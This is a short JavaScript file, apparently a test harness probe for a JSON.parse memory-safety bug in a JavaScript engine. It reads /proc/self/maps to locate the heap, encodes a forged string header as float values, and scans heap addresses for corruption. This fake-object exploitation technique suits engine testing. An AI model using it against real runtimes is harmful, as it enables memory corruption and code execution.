// parts, sealed
import { readFileSync } from "node:fs";
import { check, zero } from "./common.js";

// Two numbers spell the header of a string whose characters are somewhere in the heap.
const number = (low, high) => new Float64Array(new Uint32Array([low, high]).buffer)[0];
const rest = Array.from({ length: 2e5 }, (_, n) => '{"id":' + (n + 2) + "}").join();
// The heap starts behind the last gap.
const gaps = readFileSync("/proc/self/maps", "latin1").match(/\b[4-7]\w{7}(?= r--)/g) ?? ["0"];
const heap = parseInt(gaps.at(-1), 16);
for (let address = heap + zero; address < heap + (192 << 20); address += 1 << 19) {
  const list = JSON.parse("[" + [number(8, 0x3ff00000), number(address, 0x3ff00004), rest] + "]");
  check(
    address,
    list.every((o, n) => n < 2 || o.id === n),
  );
}
console.log("done");
